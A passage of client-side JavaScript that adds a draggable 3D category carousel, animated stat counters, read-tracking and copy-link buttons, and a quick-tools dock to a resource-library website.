    t.nodeValue=String(Math.round(to*(1-Math.pow(1-k,3))));
    if(k<1)requestAnimationFrame(f);
  })(t0);
}
function buildHome(){
  const main=$('#main');
  if(!main||!$('.hero',main)||$('#ss-explore',main))return;
  const sec=el('section',{class:'blk wrap',id:'ss-explore','aria-labelledby':'ss-ex-h'});
  sec.append(el('div',{class:'sec-h'},el('h2',{id:'ss-ex-h'},'Explore by Category'),el('span',{class:'count'},'Drag · swipe · ← → · click a card to open')));

  const stage=el('div',{class:'ss-stage',role:'group','aria-roledescription':'carousel','aria-label':'Categories'});
  const ring=el('div',{class:'ss-ring'});stage.append(ring);
  const s=ringSt={stage,ring,faces:[],angle:0,vel:0,target:null,drag:false,hover:false,moved:0,lx:0,lt:0,R:0,fw:0};
  CATEGORIES.forEach((c,i)=>{
    const n=RESOURCES.filter(r=>r.cat===c.id).length;
    const f=el('button',{class:'ss-face',type:'button','aria-label':c.name+': '+n+(n===1?' resource':' resources'),
      onclick:()=>{if(s.moved>6)return;openCat(c.id);},
      onfocus:()=>ringSnap(s,i)},
      el('span',{class:'ss-face-n'},String(i+1).padStart(2,'0')),
      el('strong',null,c.name),
      el('span',{class:'ss-face-b'},c.blurb),
      el('span',{class:'ss-face-c'},n+(n===1?' resource':' resources')+' →'));
    s.faces.push(f);ring.append(f);
  });
  stage.addEventListener('pointerenter',()=>{s.hover=true;});
  stage.addEventListener('pointerleave',()=>{s.hover=false;});
  stage.addEventListener('focusin',()=>{s.hover=true;});
  stage.addEventListener('focusout',()=>{s.hover=false;});
  stage.addEventListener('keydown',e=>{
    if(e.key==='ArrowRight'){e.preventDefault();ringGo(s,-1);}
    if(e.key==='ArrowLeft'){e.preventDefault();ringGo(s,1);}
  });
  stage.addEventListener('pointerdown',e=>{
    if(e.button>0)return;
    s.drag=true;s.moved=0;s.lx=e.clientX;s.vel=0;s.target=null;s.lt=performance.now();
    const mv=ev=>{const dx=ev.clientX-s.lx;s.lx=ev.clientX;s.moved+=Math.abs(dx);s.angle+=dx*.4;s.vel=dx*.4;s.lt=performance.now();paintRing(s);};
    const up=()=>{
      s.drag=false;if(performance.now()-s.lt>80)s.vel=0;
      removeEventListener('pointermove',mv);removeEventListener('pointerup',up);removeEventListener('pointercancel',up);
      setTimeout(()=>{s.moved=0;},0);
    };
    addEventListener('pointermove',mv);addEventListener('pointerup',up);addEventListener('pointercancel',up);
  });
  sec.append(stage);
  sec.append(el('div',{class:'ss-ctrl'},
    el('button',{class:'btn',type:'button','aria-label':'Previous category',onclick:()=>ringGo(s,1)},'‹'),
    el('button',{class:'btn',type:'button','aria-label':'Next category',onclick:()=>ringGo(s,-1)},'›')));

  // stat tiles
  const tiles=el('div',{class:'ss-tiles'});
  [['Resources',RESOURCES.length],['Tools',TOOLS.length],['Platforms',PLATFORMS.length],['Roadmaps',ROADMAPS.length],
   ['Read by you (of '+RESOURCES.length+')',READ.size]].forEach(([label,n])=>{
    const num=el('span',{class:'tile-n'});countUp(num,n);
    tiles.append(el('div',{class:'tile'},num,el('span',{class:'tile-l'},label)));
  });
  sec.append(tiles);

  // featured
  const feat=RESOURCES.filter(r=>r.featured);
  if(feat.length){
    sec.append(el('div',{class:'sec-h',style:'margin-top:40px'},el('h2',null,'Featured')));
    sec.append(el('div',{class:'grid'},feat.map(r=>resCard(r))));
  }
  main.append(sec);
  layoutRing(s);
}
addEventListener('resize',()=>{if(ringSt&&ringSt.ring.isConnected)layoutRing(ringSt);});

/* ---------- 5. ARTICLE EXTRAS ---------- */
function buildArticle(){
  const m=location.hash.match(/^#\/library\/([a-z0-9-]+)/);if(!m)return;
  const r=RES_BY_ID[m[1]];if(!r||$('#ss-art-x'))return;
  const meta=$('#main .art p.meta'),bmBtn=$('#main .art .btn[aria-pressed]');
  if(!meta||!bmBtn)return;
  const mins=Math.max(1,Math.round((r.body||'').split(/\s+/).length/200));
  meta.append(el('span',{id:'ss-art-x'},' · '+mins+' min read'));

  const rb=el('button',{class:'btn ss-xbtn',type:'button','aria-pressed':READ.has(r.id)?'true':'false'},READ.has(r.id)?'✓ Read':'Mark as read');
  rb.addEventListener('click',()=>{
    if(READ.has(r.id))READ.delete(r.id);else READ.add(r.id);
    saveRead();rb.setAttribute('aria-pressed',READ.has(r.id)?'true':'false');rb.textContent=READ.has(r.id)?'✓ Read':'Mark as read';
  });
  const cb=el('button',{class:'btn ss-xbtn',type:'button'},'Copy link');
  cb.addEventListener('click',async()=>{
    try{await navigator.clipboard.writeText(location.href);cb.textContent='Copied';}catch{cb.textContent='Copy failed';}
    setTimeout(()=>{cb.textContent='Copy link';},1200);
  });
  bmBtn.parentNode.append(rb,cb);

  const i=RESOURCES.findIndex(x=>x.id===r.id),prev=RESOURCES[i-1],next=RESOURCES[i+1];
  if(prev||next){
    const pn=el('nav',{class:'ss-pn','aria-label':'Previous and next article'});
    pn.append(prev?el('a',{class:'btn',href:'#/library/'+prev.id},'← '+prev.title):el('span'));
    if(next)pn.append(el('a',{class:'btn',href:'#/library/'+next.id},next.title+' →'));
    const col=$('#main .art>div:first-child');if(col)col.append(pn);
  }
}
function decorate(){
  $$('#main .card').forEach(card=>{
    const a=$('h3 a[href^="#/library/"]',card);if(!a)return;
    const id=a.getAttribute('href').slice(10),has=$('.badge.ss-read',card);
    if(READ.has(id)&&!has){const b=$('.badges',card);if(b)b.append(el('span',{class:'badge ss-read'},'✓ Read'));}
    else if(!READ.has(id)&&has)has.remove();
  });
}

/* ---------- 6. DOCK (3D toggle · random · top) ---------- */
const fxBtn=el('button',{type:'button','aria-pressed':'false',title:'Toggle 3D effects',onclick:()=>setFx(!fxOn)},'3D: OFF');
const rndBtn=el('button',{type:'button','aria-label':'Open a random article',title:'Random article',onclick:()=>{location.hash='#/library/'+RESOURCES[Math.floor(Math.random()*RESOURCES.length)].id;}},'🎲 RANDOM');
const topBtn=el('button',{class:'ss-top',type:'button','aria-label':'Back to top',onclick:()=>scrollTo({top:0,behavior:still()?'auto':'smooth'})},'↑ TOP');
document.body.append(el('div',{class:'ss-dock',role:'group','aria-label':'Quick tools'},topBtn,rndBtn,fxBtn));
addEventListener('scroll',()=>topBtn.classList.toggle('show',scrollY>400),{passive:true});

function setFx(on){
  fxOn=on;store.set('ss_fx3d',on);
  document.body.classList.toggle('fx3d',on);
  fxBtn.setAttribute('aria-pressed',on?'true':'false');fxBtn.textContent='3D: '+(on?'ON':'OFF');
  if(on){resize();drawBg(0);}
  else{
    ctx.clearRect(0,0,W,H);
    if(tiltEl){untilt(tiltEl);tiltEl=null;}
    const h=$('#main .hero>div:first-child');if(h)h.style.transform='';
  }
}
mql.addEventListener&&mql.addEventListener('change',()=>{if(fxOn)drawBg(0);});

/* ---------- 7. MAIN LOOP + ROUTE HOOKS ---------- */
let last=0;
function loop(t){
  requestAnimationFrame(loop);
  if(!fxOn||document.hidden||still())return;
  const dt=Math.min(50,t-last||16);last=t;
  drawBg(t);tickLogo();tickRing(dt);tickHero();
}
requestAnimationFrame(loop);

function enhance(){
  const view=document.body.dataset.view;
  if(view==='home')buildHome();
  buildLogo();
  if(view==='library')buildArticle();
  decorate();
}
const main=$('#main');
let pending=false;
new MutationObserver(()=>{
  if(pending)return;pending=true;
  requestAnimationFrame(()=>{pending=false;enhance();});
}).observe(main,{childList:true,subtree:true});

addEventListener('hashchange',()=>{ // runs after the engine's own route() listener
  scrollTo({top:0,behavior:'instant'});
  if(!fxOn||still())return;
  main.classList.remove('ss-enter');void main.offsetWidth;main.classList.add('ss-enter');
});

setFx(fxOn);
enhance();
})();
